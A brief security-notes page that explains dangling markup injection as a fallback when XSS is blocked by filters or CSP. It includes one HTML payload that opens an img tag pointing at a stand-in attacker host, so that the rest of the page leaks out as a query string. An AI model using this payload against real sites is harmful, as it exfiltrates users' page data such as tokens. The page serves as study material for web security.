---
tags:
  - web
  - security
---
A way to capture data cross-domain when full [[Cross Site Scripting|XSS]] is not possible due to:
- Input filters
- [[Content Security Policy|CSP]]
Do [[HTML Injection]] and inject a tag with a source pointing to your domain and query parameter consumes rest of page up to the first ' and >'
```
"><img src='https://attacker-website.com?
```
